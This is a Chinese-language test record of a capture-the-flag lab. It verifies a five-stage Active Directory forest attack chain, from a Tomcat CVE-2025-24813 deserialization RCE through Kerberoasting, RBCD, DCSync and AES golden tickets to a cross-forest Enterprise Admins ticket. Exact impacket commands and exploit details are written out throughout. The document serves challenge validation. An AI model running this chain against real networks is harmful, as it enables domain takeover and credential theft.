# L4-windows-forest 攻击链实测记录

本文件是这道题在 **sysfield + 分层 Windows 镜像**上的端到端实测记录，取代
`cyberfield` 仓库 `docs/archive/design/2026-10-10-windows-ad-forest-writeup.md` §8
（那一次跑在旧基线：bake 完整镜像 + `network_init="qga"`）。

两次环境的结构差异很大——旧基线一个镜像带域，分层基线用
`windows_cache` 拼 `base → management → activation → dc-role`，DC 建域改在实例期
由 `promote-domain.ps1` 完成——所以 §8 的结论不能直接当作现状。凡是两次不一致的
地方，本文以实测为准并注明原因。

- 环境：`l4-r6`，9 节点（4 docker + 5 libvirt Windows），`10.204.1.0/24`
- sysbox：`l4-f81bd7aa`（含本次修复）
- 攻击起点：`app` 容器（S1 RCE 后的 pivot，等价于选手拿到的第一个 shell）
- 结果：**五个 flag 全部从攻击路径取得，平台计分 1500**

## 1. 攻击链总览

| 段 | 动作 | flag | 分 |
|---|---|---|---|
| S1 | edge sourcemap → portal SSRF → backend 配置泄露 → app 反序列化 RCE | `314c500b…c6b598` | 100 |
| S2 | AS-REP roast + Kerberoast → 破 `svc-sql` → SQL 读 CRM | `961e2c50…4d5134` | 200 |
| S3 | `xp_cmdshell` → `mid-svc` → `addcomputer` → RBCD → DCSync → 金票 | `6f66a4c9…555b9c` | 300 |
| S4 | `fed-svc` 影子外国管理员 → 跨林 selective auth → SMB | `0e0c0cdf…396e8b` | 400 |
| S5 | `svc-fed` DCSync aurora krbtgt → EA 金票 | `4e9d4146…ed48201` | 600 |

## 2. S1 —— 链式入口（portal → backend → app）

```
edge:80
  ① GET /public/main.js.map
       → sourcesContent 里写死 internal.svc / internal.debug / internal.app
  ② SSRF：GET portal:3000/api/preview?url=<backend>:8080/api/debug
       → {"app_pivot_url":"http://10.204.1.23:8443","pivot_token":"pivot-7f3d2c9a"}
     SSRF：GET portal:3000/api/preview?url=<backend>:8080/internal/config
       → {"appkey":"appkey-4f3c2d9a"}
  ③ app:8443 是【明文 HTTP】，不是 HTTPS
  ④ CVE-2025-24813：PUT /<sid>.session  + Content-Range  + ysoserial CC6
  ⑤ GET /  Cookie: JSESSIONID=<sid>   → PersistentManager 反序列化 → RCE
  ⑥ cp /opt/app/.env /opt/tomcat/webapps/ROOT/dotenv.txt
  ⑦ GET /dotenv.txt  → svc-web 凭据 + PORTAL_FLAG
```

### 实测要点（与 §8 一致，这里补足可复现细节）

**Content-Range 必须"声称的长度大于实际发送的字节数"。**

```
Content-Range: bytes 0-1319/1325   → 文件留在 work/Catalina/localhost/ROOT/.<sid>.session  ✅
Content-Range: bytes 0-1324/1325   → DefaultServlet 认为上传完成，把临时文件搬去
                                     webapps/ROOT/，TEMPDIR 里没留下了，FileStore 加载不到  ❌
```

这是 §8 没有记下的细节，也是唯二容易误判成"payload 有问题"的地方（另一处是前导点）。

**session id 映射**：`PUT /l4rce2.session` 落成文件 `.l4rce2.session`（前导点来自
`path.replace('/','.')`），触发时 `JSESSIONID=l4rce2`（去掉前导点）。

**FileStore 目录必须等于 TEMPDIR**，所以 `tomcat-context.xml` 里刻意不写
`directory="sessions"`——写了就会和 partial PUT 的落点错开。

## 3. S2 —— AS-REP + Kerberoast

```
GetNPUsers.py globex.local/svc-vault -no-pass         # 无预认证账号
GetUserSPNs.py globex.local/svc-web:<pwd> -dc-ip dc01 -request -no-rc4
mssqlclient.py -windows-auth globex.local/svc-sql:<pwd>@sql
  SQL> SELECT * FROM billing.dbo.crm_master            -- flag2
```

### 实测要点

- **`-no-rc4` 是必需的**：域禁用了 RC4，默认参数会得到 `KDC_ERR_ETYPE_NOSUPP`。
- **Kerberoast 会同时返回 `svc-sql` 和 `svc-monitor`**。后者是蜜罐
  （`MSSQLSvc/monitor.globex.local:1433`），口令随机不可破，且 `monitor:1433`
  从 pivot 侧不可达。选手必须自己判断哪个是真的。
- **`svc-sql` 是弱口令**：`Globex-SQL-2025!`。用 `公司名-服务名-年份+符号` 的
  规则字典，第 5 个候选就命中——不需要 rockyou 级别的大字典，但需要想到这个模式。
- **TGS 解密的 keyusage 是 2，不是 9/8**。用 9/8 会在正确的口令上得到
  `ciphertext integrity failure`，很容易误判成"口令没破出来"。

## 4. S3 —— RBCD + 委派 + DCSync

```
# ① 从 SQL 挖中间账号
EXEC xp_cmdshell 'type C:\app\config\sql-svc.xml'
  → GLOBEX\mid-svc / Copper-Meadow-31!

# ② mid-svc 建机器账户
addcomputer.py -dc-ip dc01 -computer-name 'PWN01$' -computer-pass '...' globex.local/mid-svc:<pwd>

# ③ RBCD：写 SQL$ 的 msDS-AllowedToActOnBehalfOfOtherIdentity
rbcd.py -dc-ip dc01 -use-ldaps -action write -delegate-from 'PWN01$' -delegate-to 'SQL$' \
        'globex.local/svc-sql:<pwd>'

# ④ S4U2self / S4U2Proxy 冒充 dbadmin
getST.py -dc-ip dc01 -spn 'cifs/sql.globex.local' -impersonate dbadmin 'globex.local/PWN01$:<pwd>'

# ⑤ DCSync
secretsdump.py -just-dc-user krbtgt 'globex.local/dbadmin:Cobalt-Ridge-77!@dc01'

# ⑥ AES 金票
ticketer.py -aesKey <krbtgt-aes256> -domain-sid <sid> -domain globex.local -dc-ip dc01 Administrator

# ⑦ 读 flag
type C:\Challenge\flag3.txt
```

### 与 §8 的三处不一致（**以本文为准**）

**① RBCD 的写入者不是 `mid-svc`，是 `svc-sql`。**

实测 `SQL$` 对象的 ACL，只有 `svc-sql` 持有那个属性的写权限：

```
GLOBEX\svc-sql :: WriteProperty :: 3f78c3e5-f79a-46bd-a0b8-9d18116ddc79
```

`3f78c3e5-…` 正是 `msDS-AllowedToActOnBehalfOfOtherIdentity`。用 `mid-svc` 去写会得到

```
00002098: SecErr: DSID-0315165E, problem 4003 (INSUFF_ACCESS_RIGHTS)
```

`mid-svc` 的作用只有一个：它在 `CN=Computers` 上有 `CreateChild`，是建机器账户的唯一途径
（`ms-DS-MachineAccountQuota` 已被归零，`svc-sql` 自己建不了）。两条权限合起来才凑出这条路。

**② 金票必须用 AES256，不能用 NT hash。**

域禁 RC4，用 `-nthash` 伪造出来的票据会在使用时报
`KDC_ERR_ETYPE_NOSUPP(KDC has no support for encryption type)`。

**③ DC 主机名是随机的，必须动态发现。**

`promote-domain.ps1` 在 promotion 前把主机名改成 `<dc01|dc02>-<4位随机>`，所以
`DC01-IUWF` 这类名字每轮都不一样。写死主机名在 `atexec`/`smbclient` 里会直接 DNS 失败。

## 5. S4 —— 跨林 selective auth

```
smbclient.py -dc-ip dc01 -target-ip border 'globex.local/fed-svc:Amber-Falcon-88!@border'
  use federation
  get fed-service.config
```

`fed-service.config` 里是 `AURORA\svc-fed` 的凭据 + `FEDERATED_FLAG`。

### 实测要点

- 信任方向是 **Aurora 信任 Globex**（`Direction=Outbound` + `ForestTransitive=True`
  + `SelectiveAuthentication=True` + `SIDFilteringQuarantined=False`），所以是
  **Globex 的身份去访问 Aurora 的资源**。
- 跨林 SMB 走的是 referral 票链（TGT → `krbtgt/AURORA.LOCAL` → `cifs/border.aurora.local`），
  impacket 的 `smbclient` 会自动完成，前提是 `fed-svc` 在 Aurora 侧的
  Allowed-to-Authenticate 白名单里——这一条由 `forest-b-dc.ps1` 建信任时写入。

## 6. S5 —— EA 金票

```
secretsdump.py -just-dc-user krbtgt 'aurora.local/svc-fed:Federated-2026!@dc02'
ticketer.py -aesKey <aurora-krbtgt-aes256> -domain-sid <aurora-sid> -domain aurora.local \
            -extra-sid <aurora-sid>-519 Administrator
type C:\Challenge\flag5.txt
```

`-519` 是 Enterprise Admins。这条链成立的前提是 S4 的信任 **没有开 SID filtering**——
开了的话 `-extra-sid` 会被剥掉，这正是为什么 `forest-b-dc.ps1` 要显式断言
`SIDFilteringQuarantined == False`。

## 7. 网络可达性实测（隔离设计）

从 `app` pivot（S1 之后的落点）：

| 目标 | 结果 | 说明 |
|---|---|---|
| `dc01:389 / 88 / 445` | OPEN | 唯一能到域控的 pivot，S2/S3 依赖 |
| `sql:1433` | OPEN | S2 落点 |
| `monitor:1433` | BLOCKED | 蜜罐不可达，诱饵设计成立 |
| `border:445` | BLOCKED | 必须走跨林，S4 成立 |
| `dc02:389` | BLOCKED | 最深一层，S5 必须靠 EA 金票 |

从 `edge`（选手入口）：

| 目标 | 结果 |
|---|---|
| `portal:3000 / backend:8080 / app:8443` | OPEN（S1 需要）|
| `sql / monitor / border / dc02` | BLOCKED |

### 选手入口的强制范围

`metadata.yaml` 声明 `contestant_view: entry-only` + `contestant_entry_nodes: edge`，
控制面据此把凭据的 `AllowedIPs` 收敛成 **edge 的 `/32`**（`grant.go` 的
`EntryOnlyAddresses`），并在数据面用 `filteredTUN` 逐包校验
（`services/match/cmd/sysfield-access/filtered_tun.go`）：

```go
// 解密后、加密前，按 peerStore 登记的 destination 过滤，不匹配直接丢弃
if ok && t.peers.allows(src, dst, now) { accepted = append(accepted, b) }
```

`filteredTUN` **无条件启用**，不依赖任何环境变量；选手即使改本地 `AllowedIPs`
也只会得到被丢弃的包。`SYSFIELD_WG_PEER_SCOPE` 是额外的 iptables 层（默认关闭），
主隔离不依赖它。

## 8. 工具链注意事项（复现时会踩）

本机 OpenSSL 3 移除了 `md4`，`hashlib.new("md4")` 抛 `unsupported hash type`，
而 impacket 的 NTLM / RC4 路径依赖它。解法是装一个 shim：

```python
import hashlib
from Cryptodome.Hash import MD4
_orig = hashlib.new
hashlib.new = lambda n, d=b"", **kw: (_orig(n, d, **kw) if n.lower() != "md4" else
                                      type("H", (), {"hexdigest": lambda s: MD4.new(bytes(d)).hexdigest(),
                                                     "digest": lambda s: MD4.new(bytes(d)).digest()})())
```

另外 `rbcd.py` 在 Server 2025 上必须 `-use-ldaps`（强制 LDAP signing / channel binding）。

## 9. 结论

分层基线上 **S1–S5 全部可达**，五个 flag 均从攻击路径真实取得。
与旧基线的三处行为差异（RBCD 写入者、金票加密类型、DC 主机名）已在上文修正，
照本文复现不会再踩 §8 的坑。
